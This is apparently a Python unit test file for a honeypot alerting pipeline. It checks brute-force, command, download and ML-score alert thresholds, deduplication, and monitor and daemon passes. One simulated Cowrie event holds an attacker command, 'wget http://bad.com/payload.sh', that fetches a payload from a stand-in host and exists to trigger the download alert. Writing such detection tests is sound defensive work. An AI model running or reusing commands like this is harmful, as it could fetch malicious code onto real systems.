"""Unit tests for alert generation, thresholds, and single-pass monitor pipeline."""

import json
from pathlib import Path
import tempfile
import unittest

from database import get_connection, init_db
from src.alerts import (
    evaluate_session_alerts,
    generate_alert_fingerprint,
    process_alerts_for_sessions,
)
from src.ml.classifier import run_training_pipeline
from src.monitor import run_continuous_daemon, run_pipeline_pass


class TestAlertGenerationAndMonitor(unittest.TestCase):
    """Test suite verifying alert rules, threshold boundaries, deduplication, and pipeline pass."""

    def setUp(self) -> None:
        """Create isolated temporary environment for database, logs, model, and key."""
        self.temp_dir = tempfile.TemporaryDirectory()
        self.base_dir = Path(self.temp_dir.name)
        self.db_path = self.base_dir / "test_honeypot.db"
        self.log_path = self.base_dir / "cowrie.json"
        self.model_path = self.base_dir / "test_model.joblib"
        self.hmac_key_path = self.base_dir / ".hmac_key"
        init_db(self.db_path)

    def tearDown(self) -> None:
        """Clean up temporary environment."""
        self.temp_dir.cleanup()

    def test_alert_rule_brute_force_thresholds(self) -> None:
        """Verify brute force alert fires at login_attempts >= 5 and does not fire at 4."""
        session_under = {"session_id": "s-bf-4", "login_attempts": 4, "commands_count": 0, "downloads_count": 0}
        alerts_under = evaluate_session_alerts(session_under)
        self.assertEqual(len([a for a in alerts_under if a["alert_type"] == "brute_force"]), 0)

        session_exact = {"session_id": "s-bf-5", "login_attempts": 5, "commands_count": 0, "downloads_count": 0}
        alerts_exact = evaluate_session_alerts(session_exact)
        bf_alerts = [a for a in alerts_exact if a["alert_type"] == "brute_force"]
        self.assertEqual(len(bf_alerts), 1)
        self.assertEqual(bf_alerts[0]["severity"], "HIGH")

    def test_alert_rule_unauthorized_command_thresholds(self) -> None:
        """Verify unauthorized command alert fires at commands_count > 0."""
        session_zero = {"session_id": "s-cmd-0", "login_attempts": 0, "commands_count": 0, "downloads_count": 0}
        self.assertEqual(len(evaluate_session_alerts(session_zero)), 0)

        session_one = {"session_id": "s-cmd-1", "login_attempts": 0, "commands_count": 1, "downloads_count": 0}
        alerts = evaluate_session_alerts(session_one)
        cmd_alerts = [a for a in alerts if a["alert_type"] == "unauthorized_command"]
        self.assertEqual(len(cmd_alerts), 1)
        self.assertEqual(cmd_alerts[0]["severity"], "HIGH")

    def test_alert_rule_download_attempt_thresholds(self) -> None:
        """Verify download attempt alert fires at downloads_count > 0 with CRITICAL severity."""
        session_dl = {"session_id": "s-dl-1", "login_attempts": 0, "commands_count": 0, "downloads_count": 1}
        alerts = evaluate_session_alerts(session_dl)
        dl_alerts = [a for a in alerts if a["alert_type"] == "download_attempt"]
        self.assertEqual(len(dl_alerts), 1)
        self.assertEqual(dl_alerts[0]["severity"], "CRITICAL")

    def test_alert_rule_ml_thresholds(self) -> None:
        """Verify ML alert boundaries for CRITICAL malicious (>= 0.75) and WARNING suspicious (0.40 to < 0.75)."""
        session = {"session_id": "s-ml-test", "login_attempts": 0, "commands_count": 0, "downloads_count": 0}

        # 1. Malicious exactly at 0.75 -> CRITICAL
        ml_mal_75 = {"predicted_label": "MALICIOUS", "model_score": 0.75}
        alts_mal = evaluate_session_alerts(session, ml_result=ml_mal_75)
        self.assertEqual(len([a for a in alts_mal if a["severity"] == "CRITICAL" and a["alert_type"] == "ml_malicious_session"]), 1)

        # 2. Malicious at 0.74 (below threshold) -> Does NOT trigger CRITICAL malicious
        ml_mal_74 = {"predicted_label": "MALICIOUS", "model_score": 0.74}
        alts_mal_low = evaluate_session_alerts(session, ml_result=ml_mal_74)
        self.assertEqual(len([a for a in alts_mal_low if a["alert_type"] == "ml_malicious_session"]), 0)

        # 3. Suspicious at 0.74 -> WARNING
        ml_susp_74 = {"predicted_label": "SUSPICIOUS", "model_score": 0.74}
        alts_susp = evaluate_session_alerts(session, ml_result=ml_susp_74)
        self.assertEqual(len([a for a in alts_susp if a["severity"] == "WARNING" and a["alert_type"] == "ml_suspicious_session"]), 1)

        # 4. Suspicious at 0.40 -> WARNING
        ml_susp_40 = {"predicted_label": "SUSPICIOUS", "model_score": 0.40}
        alts_susp_40 = evaluate_session_alerts(session, ml_result=ml_susp_40)
        self.assertEqual(len([a for a in alts_susp_40 if a["severity"] == "WARNING"]), 1)

        # 5. Suspicious below 0.40 (0.39) -> No alert
        ml_susp_39 = {"predicted_label": "SUSPICIOUS", "model_score": 0.39}
        alts_susp_39 = evaluate_session_alerts(session, ml_result=ml_susp_39)
        self.assertEqual(len(alts_susp_39), 0)

    def test_alert_deduplication_on_repeated_processing(self) -> None:
        """Verify re-running alert processing for identical sessions does not create duplicate alerts."""
        # Insert a session that triggers both brute force and unauthorized command
        conn = get_connection(self.db_path)
        try:
            cursor = conn.cursor()
            cursor.execute(
                """
                INSERT INTO sessions (
                    session_id, start_time, source_ip, login_attempts, commands_count, downloads_count
                )
                VALUES ('sess-dup-test', '2026-11-08T12:00:00Z', '198.51.100.5', 6, 2, 0);
                """
            )
            conn.commit()
        finally:
            conn.close()

        # First pass
        res1 = process_alerts_for_sessions(self.db_path)
        self.assertEqual(res1["alerts_created"], 2)

        # Re-run pass over the exact same session
        res2 = process_alerts_for_sessions(self.db_path)
        # Alerts created on re-run must be 0 due to unique fingerprint constraint
        self.assertEqual(res2["alerts_created"], 0)

        conn = get_connection(self.db_path)
        try:
            cursor = conn.cursor()
            cursor.execute("SELECT COUNT(*) AS cnt FROM alerts WHERE session_id = 'sess-dup-test';")
            self.assertEqual(cursor.fetchone()["cnt"], 2)
        finally:
            conn.close()

    def test_single_pass_monitor_pipeline_ordering(self) -> None:
        """Verify one local pass: ingests logs -> updates sessions -> classifies -> generates alerts."""
        # Train and save a test model first
        run_training_pipeline(n_samples=150, save_path=self.model_path, random_state=42)

        # Create raw Cowrie event lines for an intrusion session: connect, 5 failed logins, 1 command, 1 download
        events = [
            {"eventid": "cowrie.session.connect", "session": "pipe-01", "src_ip": "198.51.100.77", "timestamp": "2026-11-08T10:00:00Z"},
            {"eventid": "cowrie.login.failed", "session": "pipe-01", "username": "root", "password": "p1", "timestamp": "2026-11-08T10:00:01Z"},
            {"eventid": "cowrie.login.failed", "session": "pipe-01", "username": "root", "password": "p2", "timestamp": "2026-11-08T10:00:02Z"},
            {"eventid": "cowrie.login.failed", "session": "pipe-01", "username": "root", "password": "p3", "timestamp": "2026-11-08T10:00:03Z"},
            {"eventid": "cowrie.login.failed", "session": "pipe-01", "username": "root", "password": "p4", "timestamp": "2026-11-08T10:00:04Z"},
            {"eventid": "cowrie.login.failed", "session": "pipe-01", "username": "root", "password": "p5", "timestamp": "2026-11-08T10:00:05Z"},
            {"eventid": "cowrie.command.input", "session": "pipe-01", "input": "wget http://bad.com/payload.sh", "timestamp": "2026-11-08T10:00:10Z"},
            {"eventid": "cowrie.session.file_download", "session": "pipe-01", "url": "http://bad.com/payload.sh", "outfile": "payload.sh", "timestamp": "2026-11-08T10:00:12Z"},
        ]
        with open(self.log_path, "w", encoding="utf-8") as f:
            for ev in events:
                f.write(json.dumps(ev) + "\n")

        # Execute single pass monitor
        summary = run_pipeline_pass(
            log_path=self.log_path,
            db_path=self.db_path,
            hmac_key_path=self.hmac_key_path,
            model_path=self.model_path,
        )

        self.assertEqual(summary["events_processed"], 8)
        self.assertEqual(summary["events_inserted"], 8)
        self.assertEqual(summary["sessions_reconstructed"], 1)
        self.assertEqual(summary["sessions_classified"], 1)
        self.assertGreater(summary["alerts_created"], 0)

        # Inspect database state
        conn = get_connection(self.db_path)
        try:
            cursor = conn.cursor()
            # 1. Verify sessions table has predicted_label and ml_score
            cursor.execute("SELECT * FROM sessions WHERE session_id = 'pipe-01';")
            sess = cursor.fetchone()
            self.assertIsNotNone(sess)
            self.assertEqual(sess["login_attempts"], 5)
            self.assertEqual(sess["commands_count"], 1)
            self.assertEqual(sess["downloads_count"], 1)
            self.assertIsNotNone(sess["predicted_label"])
            self.assertIsNotNone(sess["ml_score"])
            self.assertGreaterEqual(sess["ml_score"], 0.0)
            self.assertLessEqual(sess["ml_score"], 1.0)

            # 2. Verify generated alerts
            cursor.execute("SELECT alert_type, severity FROM alerts WHERE session_id = 'pipe-01';")
            alert_rows = cursor.fetchall()
            alert_types = {r["alert_type"] for r in alert_rows}

            # Should contain brute force, unauthorized command, download attempt
            self.assertIn("brute_force", alert_types)
            self.assertIn("unauthorized_command", alert_types)
            self.assertIn("download_attempt", alert_types)

            # Confirm no second pass duplicates
            summary_re = run_pipeline_pass(
                log_path=self.log_path,
                db_path=self.db_path,
                hmac_key_path=self.hmac_key_path,
                model_path=self.model_path,
            )
            self.assertEqual(summary_re["events_inserted"], 0)
            self.assertEqual(summary_re["alerts_created"], 0)
        finally:
            conn.close()

    def test_continuous_daemon_bounded_run(self) -> None:
        """Verify continuous daemon completes specified passes without unhandled exceptions."""
        run_training_pipeline(save_path=self.model_path)
        with open(self.log_path, "w", encoding="utf-8") as f:
            f.write(
                json.dumps({
                    "eventid": "cowrie.session.connect",
                    "session": "daemon-01",
                    "timestamp": "2026-11-29T12:00:00.000000Z",
                    "src_ip": "198.51.100.5",
                }) + "\n"
            )

        passes = run_continuous_daemon(
            interval_sec=0.01,
            max_passes=2,
            log_path=self.log_path,
            db_path=self.db_path,
            hmac_key_path=self.hmac_key_path,
            model_path=self.model_path,
        )
        self.assertEqual(passes, 2)

        conn = get_connection(self.db_path)
        try:
            cur = conn.cursor()
            cur.execute("SELECT COUNT(*) AS c FROM raw_events WHERE session_id = 'daemon-01';")
            self.assertEqual(cur.fetchone()["c"], 1)
        finally:
            conn.close()


if __name__ == "__main__":
    unittest.main()

